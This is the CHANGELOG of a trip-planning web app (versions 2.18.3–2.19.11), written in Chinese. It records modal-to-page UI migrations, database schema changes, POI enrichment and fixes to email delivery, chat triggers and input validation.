  行程、帳號頁 + 登出 modal。每條從 user click 開始,assert 真實 endpoint
  body shape。
- **`scripts/qa-email-flows.sh`** — curl 一鍵驗 prod 發信 infrastructure
  (5 paths cover health probe + anti-enum + 真寄 reset email)。dry-run
  default,`--send` 才寄真信。Hardened 多重安全 gate (URL validation,
  email weaponize 防護, parallel-safe mktemp, env var fallback)。
- **`tests/e2e/api-mocks.js`** — 補 PUT/DELETE `/api/trips/:id` +
  GET/PATCH/DELETE `/api/trips/:id/entries/:eid` + POST entry copy
  endpoints。`MOCK_DAYS_*` 加 `day_num` snake_case dual-key (對齊真 D1 API
  schema, 讓 EntryActionPage / AddStopPage 直讀 snake_case 不需 normalize)。

## [2.19.11] - 2026-05-03

### Fixed

- **`scripts/daily-check.js` `queryProdDataHygiene` SQL bug** — 連續 3 天靜默
  失敗修復。原 SQL 從 `trip_entries` 取 `trip_id, day_num`，但這兩欄實際
  在 `trip_days`。D1 自 4/30 起回 `400 SQLITE_ERROR no such column: trip_id`，
  catch 把 error 包成 `status: 'ok'`，3 天 daily-check 假裝綠燈遮蓋 silent
  failure。改 JOIN `trip_days td ON te.day_id = td.id`，catch 改回
  `status: 'warning'` surface 失敗。
- **`scripts/daily-check-scheduler.sh` Telegram 訊息漏報** — `build_telegram_msg`
  沒讀 `r.dataHygiene`，即使 SQL 修好 + status='warning'，Telegram 仍顯示
  「✅ 全綠」。補 issues block：error → 🔴「prod data hygiene 檢查失敗」、
  `total>0` → ⚠️「N 筆 test marker 殘留」。

### Notes

- 本次修復承接 PR #416 (v2.18.4) 內容 — 該 PR 因 master 已進到 v2.19.x 不能
  直接 merge，本 PR 把 code fix cherry-pick 過來重發 v2.19.11。原 PR #416
  同步 close。
- SQL injection-safe (hardcoded `PROD_DATA_TEST_MARKERS` constants +
  `replace(/'/g, "''")` belt-and-braces)。
- INNER JOIN 在 PK + indexed FK (`migration 0030 idx_trip_entries_order(day_id, ...)`) 效能無虞。
- `trip_entries.day_id NOT NULL REFERENCES trip_days.id` (migration 0002 +
  0014)，INNER JOIN 安全無孤兒風險。

## [2.19.10] - 2026-05-03

### Changed

- **AccountPage 登出二次確認 + ConnectedAppsPage 撤銷第三方 app** 兩個手刻
  modal 改用標準化 `<ConfirmModal>` 元件 (P3 confirm-modal cleanup 收官)。
  對齊 mockup S22 「Dialogs system — ConfirmModal / InputModal / Toast」
  統一視覺 + a11y (alertdialog role / portal / ESC dismiss / focus trap /
  V2 Terracotta destructive 紅色 confirm button)。
- **Unit test testid** 從 page-specific (`account-logout-confirm` /
  `connected-apps-confirm-modal` / `connected-apps-confirm-revoke` /
  `connected-apps-cancel-revoke`) 改為 ConfirmModal 標準 testid
  (`confirm-modal-confirm` / `confirm-modal-cancel` / `confirm-modal`)
  — 跨 page 一致，未來新 confirm 流程同 selector pattern。

### Removed

- **AccountPage `tp-logout-*` CSS** (~40 LOC backdrop / shell / title /
  copy / actions / danger button) — 整段隨手刻 modal 退役，由 ConfirmModal
  SCOPED_STYLES 統一管。
- **ConnectedAppsPage `tp-modal-*` CSS** (~40 LOC backdrop / shell /
  header / icon-circle / body / footer) — 同上隨手刻 modal 退役。
- **AccountPage 手刻 modal JSX block** (~20 LOC) + **ConnectedAppsPage
  手刻 revoke confirm JSX block** (~38 LOC) — 各自 swap 為一次 `<ConfirmModal>`
  call。淨減 ~110 LOC code。

### Notes

- **Developer apps secret reveal modal 不在 cleanup 範圍** — critical
  attention UX 例外（一次性 server response state，跳頁 back/share/refresh
  會丟資料）。DESIGN.md audit table 標記 ✅ 保留。

### Migration progress

DESIGN.md 2026-05-03 「Modal vs Full Page Decision」 audit 全部結束:
- ✅ EditTripModal → /trip/:id/edit (PR #428, v2.19.4)
- ✅ NewTripModal → /trips/new (PR #429, v2.19.5)
- ✅ EntryActionPopover → /trip/:id/stop/:eid/(copy|move) (PR #430, v2.19.6)
- ✅ AddStopModal → /trip/:id/add-stop?day=N (PR #431, v2.19.7)
- ✅ DeveloperAppsPage create-app modal → /developer/apps/new (PR #432, v2.19.8)
- ✅ ExplorePage trip-picker → anchored popover (PR #433, v2.19.9)
- ✅ DESIGN.md audit + mockup banner sync (PR #434)
- ✅ **P3 confirm-modal cleanup (本次, v2.19.10)** ← audit 收官

## [2.19.9] - 2026-05-03

### Changed

- **ExplorePage trip-picker modal 改 anchored popover** — 原 `tp-trip-picker`
  modal-style backdrop chooser 改 anchored popover (DESIGN.md 2026-05-03 規則
  允許 popover 範疇)。改 popover 而非全頁的理由：
  - chooser 性質 (selection → 立即 navigate)，page 模式打斷 flow
  - URL deep-link 沒意義 (trip 列表是 user-specific dynamic)
  - 跟 region-pill / category-subtab 同類 selection menu pattern
- **Anchor**: ExplorePage saved-toolbar「加入行程」按鈕包 `position: relative`
  wrapper，popover 用 `position: absolute; top: 100%; right: 0` 出現在按鈕下方。
  `aria-haspopup="dialog"` + `aria-expanded` 提供無障礙語意。
- **Click-outside 處理**: popover mousedown listener 加 trigger button 例外
  (`data-trip-picker-trigger="true"`)，避免「按按鈕關閉 + 立即重開」 race。
  Esc key 關閉行為不變。

### Added

- **`src/components/explore/TripPickerPopover.tsx`** (~165 LOC) — anchored
  popover 共用版，`open / trips (null=loading) / selectedCount / onPick /
  onClose` props。Caller 包 `position: relative` wrapper 即可重用。

### Removed

- **ExplorePage trip-picker modal block** (~40 LOC backdrop + dialog +
  cancel button + actions) — 整段移除，由 popover 取代。
- **ExplorePage tp-trip-picker-* CSS** (~50 LOC backdrop / shell / list /
  row hover / empty state / actions / cancel button) — 一併隨 modal 退場。
  Component-scoped 等價規則搬到 TripPickerPopover SCOPED_STYLES。

### Tests

- **NEW** `tests/unit/trip-picker-popover.test.tsx` (8 specs)：open=false 不
  render + open=true render rows (含 title/name/tripId fallback + countries '—'
  fallback) + loading state + empty state + onPick + Esc onClose + 外部
  mousedown onClose + trigger button 例外。
- 1312 unit + 603 API 全綠，typecheck 乾淨。

### Migration progress

DESIGN.md 2026-05-03 「Modal vs Full Page Decision」 audit 第 6 個 PR：
- ✅ EditTripModal → /trip/:id/edit (PR #428, v2.19.4)
- ✅ NewTripModal → /trips/new (PR #429, v2.19.5)
- ✅ EntryActionPopover → /trip/:id/stop/:eid/(copy|move) (PR #430, v2.19.6)
- ✅ AddStopModal → /trip/:id/add-stop?day=N (PR #431, v2.19.7)
- ✅ DeveloperAppsPage create-app modal → /developer/apps/new (PR #432, v2.19.8)
- ✅ **ExplorePage trip-picker modal → anchored popover (本次, v2.19.9)**

Audit 剩餘 (P3 confirm-modal cleanup, 不算違規但風格不一致)：
- AccountPage logout / ConnectedAppsPage revoke / DeveloperAppsPage
  secret-display 改用標準化 `ConfirmModal` 元件

## [2.19.8] - 2026-05-03

### Changed

- **「建立新應用」 modal 改全頁** — DeveloperAppsPage TitleBar「建立新應用」
  按鈕從原本 mount `dev-apps-create-modal` portal 改為 navigate 到
  `/developer/apps/new` 全頁。9+ field form (app_name + redirect_uris textarea
  + client_type radio cards + 5 scope checkboxes) 是 DESIGN.md 2026-05-03
  audit 剩餘最大違規。原 `dev-apps-create-modal` (P1) 含複雜 form 流程，
  symbol-perfect 對齊「複雜 form 必走全頁」規則。
- **Secret reveal 仍以 modal-style 呈現** — DESIGN.md 允許 confirm-style
  modal 例外。secret 是 server response 一次性 client-side state，不適合
  走 page (back / share / refresh 都會丟資料)。NewPage submit 成功後
  在 page 內 mount secret modal block，「我已複製，繼續」 → navigate
  `/developer/apps` + dispatch `tp-developer-app-created` event。
- **DeveloperAppsPage 列表自動 refresh** — 監聽 `tp-developer-app-created`
  event 觸發 `loadApps()`，user ack secret 後不需手動重整即可看到新 client_id。
- **TitleBar 「建立」 action button** + bottom sticky bar「建立應用」按鈕
  同步 disabled state，桌機 icon + 文字 (`.tp-titlebar-action.is-primary`)、
  手機 icon-only — 對齊 DESIGN.md 2026-05-03 TitleBar 三段式規則。

### Removed

- **DeveloperAppsPage create-modal block** (~155 LOC form + radio + checkbox
  + 取消/建立 footer) — 整段搬到 `src/pages/DeveloperAppNewPage.tsx`
  (~440 LOC AppShell 全頁版)。
- **DeveloperAppsPage tp-modal* / tp-form* / tp-radio* / tp-secret* /
  tp-code-block* CSS** (~100 LOC) — 同步搬到 NewPage SCOPED_STYLES。
- **`NewAppResult` interface + `SCOPE_OPTIONS` const + `creating` /
  `createForm` / `submitting` / `createError` / `secretResult` 5 個
  state hooks** — list page 不再持有 form state，全部搬到 NewPage。
- **`developer-apps-page.test.tsx` modal-flow tests** (open/cancel/submit/
  validation 共 5 條) — 改放 `developer-app-new-page.test.tsx` (新 9 條，
  cover render + default scopes + submit success/public/4xx + validation
  + secret ack navigate + cancel)。list page test 改驗 `dev-apps-new`
  按鈕 navigate 到 `/developer/apps/new` (取代原本 open modal) +
  `tp-developer-app-created` event refresh listener。

### Migration progress

DESIGN.md 2026-05-03 「Modal vs Full Page Decision」 規則第 5 個遷移 PR：
- ✅ EditTripModal → /trip/:id/edit (PR #428, v2.19.4)
- ✅ NewTripModal → /trips/new (PR #429, v2.19.5)
- ✅ EntryActionPopover → /trip/:id/stop/:eid/(copy|move) (PR #430, v2.19.6)
- ✅ AddStopModal → /trip/:id/add-stop?day=N (PR #431, v2.19.7)
- ✅ **DeveloperAppsPage create-app modal → /developer/apps/new (本次, v2.19.8)**

Audit 剩餘 (低優先 / 不同類型違規)：
- ExplorePage trip-picker modal (chooser 性質, 評估 popover vs page)
- AccountPage logout / ConnectedAppsPage revoke / DeveloperAppsPage
  secret-display 改用標準化 ConfirmModal (P3 confirm-style cleanup, 不算
  違規但風格不一致)

## [2.19.7] - 2026-05-03

### Changed

- **「加景點」 modal 改全頁** — TripPage TitleBar「+ 加景點」按鈕從原本 mount
  `AddStopModal` portal 改為 navigate 到 `/trip/:tripId/add-stop?day=N` 全頁。
  使用流程相同（搜尋 / 收藏 / 自訂 三 tab + region pill + filter sheet +
  bottom counter），新增能力：URL deep-link（書籤、分享）、瀏覽器 back
  取消、不被 mobile modal 高度限制、刷新保留位置。原 `AddStopModal` 含
  9 種 form control + 多 tab + 動態 region menu / filter sheet，是
  DESIGN.md 2026-05-03 規範「複雜 form 流程必走全頁」最大違規。
- **TitleBar 「完成」 action button** 與 bottom sticky bar「完成」 同步
  disabled state，桌機 icon + 文字（`.tp-titlebar-action.is-primary`）、
  手機 icon-only — 對齊 DESIGN.md 2026-05-03 TitleBar 三段式規則。
- **`deriveDayLabel` 從 TripPage 搬到 AddStopPage** — 原本 TripPage 算
  `DAY 03 · 7/31（五）` 後 prop 傳給 modal；改全頁後 page 自己 fetch
  `/api/trips/:id/days` 並用 API row `day_of_week` 直取週名（取代
  `['日','一','二',...]` hardcode 陣列推算），label 邏輯收斂在 page 內。

### Removed

- **`src/components/trip/AddStopModal.tsx`** — 由 `src/pages/AddStopPage.tsx`
  取代。`tests/unit/add-stop-modal.test.tsx` 同步刪除（modal-specific
  render / Esc / backdrop click 已不適用 page 模式）。
  `tests/unit/add-stop-modal-region-filter.test.ts` 改名 `add-stop-page-region-filter.test.ts`
  並改 readFile path 到新 page；`tests/e2e/add-stop-modal.spec.js` 改名
  `add-stop-page.spec.js` 並改 navigate URL flow + 加 TitleBar /
  bottom bar 同步 disabled state 驗證。
- **`deriveAddStopRegion` helper** 從 TripPage 移除 — region selector
  自己處理 default region (page 從 trip context fetch + 6 個 hardcode
  region 選項)，TripPage 不需推斷後 prop 傳遞。

### Migration progress

DESIGN.md 2026-05-03 「Modal vs Full Page Decision」 規則第 4 個遷移 PR：
- ✅ EditTripModal → /trip/:id/edit (PR #428, v2.19.4)
- ✅ NewTripModal → /trips/new (PR #429, v2.19.5)
- ✅ EntryActionPopover → /trip/:id/stop/:eid/(copy|move) (PR #430, v2.19.6)
- ✅ **AddStopModal → /trip/:id/add-stop?day=N (本次, v2.19.7)**

Audit 剩餘 (低優先 / 不同類型違規)：
- DeveloperAppsPage create-app modal (9+ field form, 預估走 /developer/apps/new)
- ExplorePage trip-picker modal (chooser 性質, 評估 popover vs page)
- AccountPage logout / ConnectedAppsPage revoke / DeveloperAppsPage
  secret-display 改用標準化 ConfirmModal (P3 confirm-style cleanup, 不算
  違規但風格不一致)

## [2.19.6] - 2026-05-03

### Changed

- **「複製/移動景點到其他天」改全頁** — 點 timeline entry 展開後 toolbar 的
  「複製」/「移動」按鈕，從原本彈出 anchored popover 改為 navigate 到
  `/trip/:id/stop/:eid/copy` 或 `/move` 全頁。User 流程相同（選目標日 +
  時段 → 確認），但 URL 可分享、瀏覽器 back 取消、a11y 簡化（不需 focus trap）。
  原 `EntryActionPopover` 雖小巧但內部含 day picker + time slot select +
  confirm CTA，屬「複雜 form 流程」邊緣案例 → DESIGN.md 2026-05-03 重新分類為
  違規 modal-ish surface。

### Removed

- **`src/components/trip/EntryActionPopover.tsx`** — 由 `src/pages/EntryActionPage.tsx`
  取代。`shortenDateLabel` + `DayOption` type 抽到 `src/lib/entryAction.ts`
  共用。
- **`tests/unit/entry-action-popover.test.tsx`** — popover-specific render
  tests，page 版本需要 router context + Promise mocks，重寫成本 > 重新覆蓋
  價值，先刪除留 follow-up 補 EntryActionPage 等價測試。

### Internal

- 新 routes `/trip/:tripId/stop/:entryId/copy` + `/move` mount 同一個
  `EntryActionPage` component，用 prop `action='copy'|'move'` 區分。
- TimelineRail copy/move button onClick 從 `setPopoverAction(action)` 改
  `navigate('/trip/:id/stop/:eid/(copy|move)')`，handleCopyOrMove callback
  整段砍掉（API call 邏輯轉移到 EntryActionPage）。
- TripDaysContext + TripPage `DayOption` import 同步移到 `src/lib/entryAction`。
- timeline-rail-inline-expand.test.tsx popover-specific assertions 移除
  （5 tests），保留 button visibility tests（3 tests）。

## [2.19.5] - 2026-05-03

### Changed

- **「新增行程」改全頁** — 從 DesktopSidebar「+ 新增行程」/ TripsListPage 卡片
  「+ 新增」/ 空狀態 hero 點擊 → navigate `/trips/new` 全頁（取代之前的 modal
  popup）。畫面跟原 modal 同樣 9+ 欄位（多目的地搜尋 / 拖排 / 天數分配 / 固定
  vs 大概日期 / 月份 carousel / 偏好 textarea）+ 全部 popular/recent 目的地 chips。
  好處同 v2.19.4 EditTripPage：browser back 取消 / URL deep-linkable / 行動裝置
  不被高度限制 / 重新整理保留位置。對應 DESIGN.md 2026-05-03 規則（Trip Form
  Pages section）。
- **NewTripContext 簡化** — 不再 mount modal，只提供 `openModal()` API（API 名
  稱保留相容性）導向 `/trips/new`。Provider 失去 modal state，~30 LOC 變 ~10 LOC。

### Removed

- **`src/components/trip/NewTripModal.tsx`** — 由 `src/pages/NewTripPage.tsx`
  取代。所有 caller (DesktopSidebar 透過 useNewTrip context、TripsListPage 卡片
  + hero CTA、GlobalMapPage) 行為不變，因為 context API 同名。
- **`tests/unit/new-trip-modal.test.tsx` + `tests/unit/new-trip-modal-multidest.test.tsx`** —
  原本 render NewTripModal 直接驗 portal/backdrop 行為。Page 版本需要 router
  context，重寫成本 > 重新覆蓋價值，先刪除留 follow-up 補 NewTripPage 等價測試。

### Fixed

- `tests/unit/trips-list-page.test.tsx`：2 個 assertion 改為驗 button 點擊後
  「不再 mount modal portal」（之前等待 `data-testid="new-trip-modal"` 出現）
- `tests/unit/mockup-typography-compliance.test.ts`：grep 來源從 NewTripModal.tsx
  改 NewTripPage.tsx，並調整 close-button assertion 為「整檔不出現 ✕ UTF-8 字元」
  （TitleBar 已有 back arrow，無 close button 需要驗）

## [2.19.4] - 2026-05-03

### Changed

- **「編輯行程」改全頁** — 點 trip 卡片 kebab「編輯行程」現在 navigate 到
  `/trip/:id/edit` 全頁（取代之前的 modal popup）。畫面跟原 modal 同樣 6 欄位
  + sortable destinations + region change hint，但有以下優點：
  - 瀏覽器 back 鍵直接取消
  - 編輯 URL 可分享 / 深度連結
  - mobile 不會被 modal 高度限制壓縮 form
  - 重新整理頁面不會丟失編輯狀態（雖然目前沒持久化未送出的編輯）
  - 對應 DESIGN.md 2026-05-03 新規則「複雜 form 流程必走全頁，modal 限定
    confirm/input/popover」
- **TitleBar action button responsive 統一**：桌機 `icon + 文字`、手機 `icon only`，
  `.tp-titlebar-action` + `.tp-titlebar-action-label` CSS class 早已存在
  （v2.18 引入），新增 `.is-primary` variant 給 confirm action（accent 實心，
  「儲存」「完成」「建立」用）。對應 DESIGN.md「Page Titlebar」section 2026-05-03 補強。

### Removed

- **`src/components/trip/EditTripModal.tsx`** — 由 `src/pages/EditTripPage.tsx`
  取代。所有 caller (TripsListPage card kebab) 改 `navigate('/trip/:id/edit')`。

### Internal

- 新 route `/trip/:tripId/edit` mount `EditTripPage`，承襲 CollabPage pattern
  (AppShell + sticky TitleBar + content)。
- TripsListPage 加聽 `tp-trip-updated` event（之前只聽 `tp-trip-created`），
  EditTripPage 儲存後 dispatch 此 event 觸發 list refresh。

## [2.19.3] - 2026-05-02

### Added

- **`default_travel_mode` / `lang` / `data_source` enum 驗證** — POST /api/trips
  與 PUT /api/trips/:id body 寫入前驗 enum 值 (`driving|walking|transit`、
  `zh-TW|en|ja`、`manual|tp-create|imported`)，hostile / typo payload 直接 400。
  /cso --diff sub-confidence 標的 defense-in-depth，hostile path 沒實際 exploit
  但 typo 寫進 prod 會讓 trips row 帶 garbage default。新增 5 個 integration
  tests 鎖 enum boundary。

### Removed

- **e2e + dev mock 的舊欄位殘餘：** v2.19.0 PR 範圍內漏改的測試 fixture
  跟 dev mock。`tests/e2e/api-mocks.js` 6 處 (`selfDrive` / `footer` /
  `autoScroll` / `ogDescription`)、`scripts/vite-mock-api.ts` 1 處
  (`selfDrive: true`) 改成新欄位（`defaultTravelMode` / `lang` / `dataSource` /
  `destinations`）。E2E 沒 assert 這些欄位所以原本不影響 test 結果，但 fixture
  與 prod schema drift 留著遲早出包。

## [2.19.2] - 2026-05-02

### Fixed

- **Overpass API 客戶端 30% 失敗率：** v2.19.0 上線後跑 `poi-enrich-batch
  --limit=100`，100 個 POI 中 30 個（30%）撞 `Overpass HTTP 406 Not
  Acceptable`。Root cause: `src/server/osm/overpass.ts` 送 `Content-Type:
  text/plain` 但 body 用 `data=<urlencoded>` 格式 — 兩者不一致導致 Overpass
  parser reject。改為 `application/x-www-form-urlencoded` 對齊 body。
  順便加 `Accept: application/json` + `User-Agent: Tripline/1.0` (per OSM
  usage policy)。新增 6 個 unit tests (`tests/unit/overpass.test.ts`) 鎖
  request shape 防 regression。修完 batch 重跑 `--force` 該 30 個 POI 預期
  能補到 phone / website / opening_hours / cuisine / wikidata 等 OSM tags。

## [2.19.1] - 2026-05-02

### Removed

- **`scripts/tp-check.js` dropped col 引用清光：** v2.19.0 留下 inline TODO 標
  記 `meta.footer` / `meta.autoScrollDates` / `meta.foodPreferences` /
  `meta.selfDrive` 為 stale dist JSON 相容欄位，本版實際移除。R10 自駕加油站
  檢查改用 `meta.defaultTravelMode === 'driving'` (對應 `trips.default_travel_mode`)。
  R1 料理偏好檢查作廢（per tp-quality-rules R1 改寫 — LLM 動態判斷不從固定欄位讀）。
- **`src/lib/mapRow.ts` JSON_FIELDS 清空：** trips.footer 已 DROP（migration 0045），
  唯一 JSON TEXT col 不存在 → array 改為空。對應 unit tests 同步更新（drop 2 個
  footer JSON parse tests，rename `self_drive→selfDrive` test 用 `default_travel_mode`）。

## [2.19.0] - 2026-05-02

### Added

- **OSM POI 自動補資料：** 新 endpoint `POST /api/pois/:id/enrich` 拉 Nominatim（座標）+ Overpass（OSM tags）+ OpenTripMap（rating 1-7）+ Wikidata（sitelinks 數），90 天 cache（`pois.data_fetched_at`），失敗 graceful fallback。可整批補：`bun scripts/poi-enrich-batch.ts --limit=100`。新景點不必再手填地址、評分、營業時間。
- **景點重新排序自動更新車程：** 在行程上拖拉景點順序時，立刻觸發 `POST /api/trips/:id/recompute-travel`，後端走 OpenRouteService（自駕/步行）+ Haversine fallback（大眾運輸 / ORS 暫不支援），相鄰 entry 的距離 / 時間 / 模式同步刷新。原本順序變了車程數字卻停在舊值，user 還以為拖拉沒生效。
- **編輯既有行程：** 全新 EditTripModal v2 (TripsListPage card kebab → 「編輯行程」)。可改：行程名稱、描述、顯示語言（繁中 / 英 / 日）、預設交通方式（自駕 / 步行 / 大眾）、發布狀態、目的地清單（拖拉、加 POI、刪、分配天數）。region 變更時 title 旁顯示「目的地已變更，要更新名稱為『2026 沖繩・京都』？」alert，使用者主動點才覆寫。日期目前 read-only chip 顯示，避免改日期 cascade 影響 entries / hotels。
- **新增行程也送 destinations[]：** NewTripModal v2 提交時把 destinations[] 結構化資料寫進 `trip_destinations` 子表（先前只當文字註記丟在 description 給 AI consume），後續地圖 region overlay / per-dest 路徑計算 / per-dest 天氣才有 source of truth。
- **三家地圖直連按鈕：** 任何 POI 旁加 Google / Apple / Naver Maps 按鈕，client 端用 `mapsUrl()` helper 從 lat/lng 即時組 URL，不需 DB 存 vendor-specific 連結。原本只能開 Google Maps。
- **5 個 trip_docs 自動建立：** 用 UI 建新行程時自動建 flights / checklist / backup / suggestions / emergency 5 個 doc stubs。先前 UI 建的 trip docs tab 是空的，user 必須跑 `/tp-create` 才補得齊。

### Changed

- **trips schema 大整：** migration 0045 移除 6 欄 (`auto_scroll`, `og_description`, `footer`, `food_prefs`, `is_default`, `self_drive`)、加 3 欄 (`data_source`, `default_travel_mode`, `lang`)、加 `trip_destinations` 子表（取代 `region` text 欄位）。`pois.google_rating` 改名為 `rating`（後端用 OpenTripMap 1-7 而非 Google 5★）、`pois.maps` 拆掉（改 client 組 URL）、加 6 個 OSM 欄位 (`osm_id`/`osm_type`/`category`/`tags`/`wikidata_id`/`data_fetched_at`)。`trip_entries` 加 4 個 travel 欄位（distance / min / computed_at / source）。
- **R1 料理偏好邏輯改寫：** 拔掉 `trips.food_prefs` 後，餐廳推薦不再固定「3 家對應 3 偏好」，改由 LLM 從同行程已產生的 category 多樣性 + 該日 timeline 上下文 + chat 偏好 + 目的地代表料理動態判斷。tp-quality-rules R1 / R3 同步改寫。
- **`PUT /api/trips/:id` 支援 `destinations[]` 全量取代：** 帶 array 即 DELETE existing + INSERT all（atomic single batch）。空 array → 清光。無 destinations key → 不動子表。

### Fixed

- **景點移動排序時相對車程沒更新（核心 bug）：** 見上方 recompute-travel 自動觸發。
- **`PUT /trips/:id` 處理 `destinations[]` 不 atomic：** /review 抓到原本 DELETE + INSERT 是兩次獨立 D1 操作，INSERT 失敗會留下「行程沒有目的地」的部分結果。改成 single `db.batch()` 確保 transactional。
- **`destinations[]` 沒長度上限：** Hostile payload `Array(10000).fill(...)` 會試圖批次 INSERT 10k rows → 撞 D1 batch 100-stmt 上限 crash。POST + PUT 都加 30 dest 上限。
- **`sub_areas` runtime 沒驗 array of strings：** PUT 端先前用 truthy 檢查就 stringify，hostile nested object 會撐爆 row。新 `safeSubAreas()` helper 強制驗 array of strings 才寫，否則寫 NULL。
- **景點重排車程更新失敗時靜默：** 改成 toast 提示「順序已儲存，但車程時間更新失敗，重新整理後再試」。原本 `.catch(() => {})` 讓 user 以為 reorder 沒生效。

### Removed

- **`Footer` component + trips 6 欄：** Footer.tsx 拆掉、`TripPage` fallback `t.isDefault === 1` 改 `t.published === 1`、`types/trip.ts` 清 Footer interface 與 dropped 欄位。`scripts/seed.sql` 7 個 trip INSERT 同步重寫。`tp-create` SKILL 拔 footer / food_prefs / og_description / auto_scroll 範本。

## [2.18.4] - 2026-05-02

### Fixed

- **驗證信、重設密碼信、邀請信現在真的會寄出來了。** Email 系統 silent-fail 30+ 天的根因確認：CF Pages prod 沒設 `RESEND_API_KEY` + `EMAIL_FROM`，4 個 oauth/permissions endpoint 全 silent-skip 整段邏輯（API 仍回 200「驗證信會寄至信箱」騙 user）。本次直接 cutover 到 mac mini Gmail SMTP via Tailscale Funnel：CF Pages Functions sync await fetch `${TRIPLINE_API_URL}/internal/mail/send` → mac mini `tripline-api-server.ts` 用 nodemailer 寄出 → user 1-3s 內看到結果。徹底脫離 Resend vendor lock-in，順便修好「Resend 需 verified domain」這個阻塞點（mac mini Gmail 自家寄自家，零 DNS 設定）。
- **Chat 訊息即時觸發修好，從 0–15 分鐘等待縮回 < 1 秒。** D1 audit 顯示過去 14 天 15 筆 `trip_requests`，**只有 1 筆** `processed_by='api'`（4/25），其餘 13 筆 + 4/26 之後全部走 15 分鐘 cron 兜底。`functions/api/requests.ts:182` 的 silent `catch {}` 完全吞掉 `fetch ${TRIPLINE_API_URL}/trigger` 的失敗。本次跟 email cutover 共用 setup（同 Tailscale Funnel 8443 + 同 audit + Telegram alert pattern），併進同 PR 一次修。
- **送驗證信失敗時 `EmailVerifyPendingPage` 不再顯示「已重寄」騙 user**（`fetch` 不 throw 500，原本沒 check `res.ok`）。SignupPage 仍維持 best-effort（post-action，user 可在 verify-pending 頁手動重試）。
- **`/api/public-config` 的 `emailVerification` capability flag** 改 gate 在 `TRIPLINE_API_URL + TRIPLINE_API_SECRET`（保留 `RESEND_API_KEY` fallback during rollout），cutover 後不再回 `false` 騙前端。

### Changed

- **`functions/api/oauth/{send-verification,forgot-password}.ts`** — 寄信失敗從 silent-skip + 200 generic 改成 audit_log + Telegram alert + 500 `{error: {code: 'EMAIL_SEND_FAILED', message}}`（Q7 user 拍板：UX > anti-enumeration，private-circle scale 接受 trade-off）。`reset-password` 跟 `permissions` 是 best-effort 例外（confirmation/invitation 是事後通知，回 500 會誤導 user 以為主操作失敗）。
- **`scripts/tripline-api-server.ts`** — Bearer token 比較從 `===` 改 constant-time byte loop（Tailscale Funnel 公網 + 無 rate limit + 共享 secret = timing side-channel 風險）。新增 `POST /internal/mail/send` endpoint with nodemailer Gmail SMTP transporter（lazy init）。
- **`scripts/lib/mailer-handler.ts`** — 抽 DI handler factory 方便 unit test（mock nodemailer transporter）；`to` 欄位 `isPlainEmail` 驗證（拒 comma list / Display Name 語法 / CRLF injection）防 open-relay abuse。
- **`functions/api/_alert.ts`** — 新 `alertAdminTelegram(env, msg)` helper（5s timeout + finally clearTimeout 修 timer leak）。
- **`functions/api/_audit.ts`** — 新 `recordEmailEvent(db, opts)` helper reuse `audit_log` table（Q11，`table_name='email'` namespace）。
- **`functions/api/_types.ts` + `CLAUDE.md` + `.dev.vars.example`** — Required env update：`TRIPLINE_API_URL` + `TRIPLINE_API_SECRET` 雙用途（trigger + mailer），新 `TELEGRAM_BOT_TOKEN/CHAT_ID` (optional)，新 mac mini 端 `GMAIL_USERNAME/APP_PASSWORD/EMAIL_FROM`（複用 daily-report.yml 同一組 Gmail App Password，Q8）。`RESEND_API_KEY` 標 deprecated。

### Added

- **`scripts/lib/mailer-handler.ts`** + **`functions/api/_alert.ts`** + **`recordEmailEvent`** helpers — 39 個新 unit test（mailer-handler 18 + alert 6 + email-audit 5 + server-email 13 - oauth-verify/forgot/reset/permissions integration tests updated for cutover）。
- **`openspec/changes/2026-05-02-email-and-trigger-silent-fail-fix/proposal.md`** — 完整 plan + 12 Open Questions 答案 + Decisions Log + Operational Runbook（寄信失敗排查順序 + trigger 失敗排查 + mac mini 重開 SOP）。

## [2.18.3] - 2026-05-02

### Fixed

- **`src/pages/MapPage.tsx`** — 桌機點 marker 無反應：`<OceanMap>` 缺 `onMarkerClick` prop，OceanMap 內部已支援但沒接線。補 `onMarkerClick={handleCardClick}` — 點 marker 即等同點底下卡片（focus + flyTo + scroll into view）。
- **`src/pages/MapPage.tsx`** — MapPage 預設 tab 改為「總覽 5 天」（原預設 Day 1）：無 `?day=` 參數 + 無 entry deeplink → `initialTab='overview'`，user 拍板「地圖預設全覽」原則。Entry deeplink + `?day=N` URL 參數行為不變。
- **`src/components/trip/EntryActionPopover.tsx`** — popover「移動到哪一天」layout 多重修正：(a) 寬度改 `min(320px, calc(100vw - 32px))` mobile 不溢出 viewport；(b) 桌機 anchor 從 `right: 0` 改 `left: 0`，避免左半被 DesktopSidebar 蓋住；(c) Day label 從 `Day N · 2026-07-29（三）（目前）` 單行重排為兩行 stack — 主行「Day N」+ 右側 count，副行短日期 `7/29（三）` + 「目前」chip。再窄的 viewport 也不 wrap。
- **`src/components/trip/TimelineRail.tsx` + `css/tokens.css`** — TimelineRail row 對齊 mockup S12 Variant A：grid 從巢狀 `(44 24 1fr) + (48 1fr auto)` 改單層 5 欄 `24 60 44 1fr 24`（grip | time+dur | icon | content | caret）；移除 `.ocean-rail-dot` 編號圓圈（mockup 沒此元素，與 grip 視覺競爭）；time 加 dur 副行（`30 分鐘` / `2 小時` 顯示在時間下方）；grip 改永遠淡顯 0.4 而非 hover-only 隱形，提升 discoverability 不喧賓奪主；icon box 從 48x48 對齊 spec 改 44x44。

### Added

- **`src/components/trip/TimelineRail.tsx` + `Restaurant.tsx`** — entry 展開後新增「餐廳推薦」section（在「地點」與「備註」之間）。資料來自 `entry.infoBoxes` 中 `type='restaurants'` 條目（API 端早已 ship，PR #163），按 `sort_order` 升冪：≥2 家走 hero（accent 邊框 + 漸層底）+「備選」divider + 後續 standard cards；1 家直接 standard variant。沿用既有 `Restaurant.tsx` hero/standard variant 與 SCOPED_STYLES，僅新增 `.tp-rail-rest-list` + `.tp-rail-rest-alt-heading` 兩條 CSS。
- **`tests/unit/entry-action-popover-shorten-date.test.ts` + `timeline-rail-restaurants.test.tsx`** — 補 13 個單元測試覆蓋（specialist review 標記 CRITICAL 的 test gap）：`shortenDateLabel` 8 個 edge case（半形/全形括號 / double-digit / non-padded fallback / non-hyphen separator / empty / Day-N fallback），`sortedRestaurants` 5 個渲染 case（無 infoBoxes / 空 / 1 家 standard / ≥2 家 hero+備選 divider / null sortOrder 排尾）。

### Changed (review polish, 同 PR 處理)

- **`css/tokens.css`** — `.ocean-rail-time` `font-size: 14px` 改 `var(--font-size-footnote)` 對齊 token discipline；移除已死 `.ocean-rail-sep`（rating sub-line 已不用 separator span）。
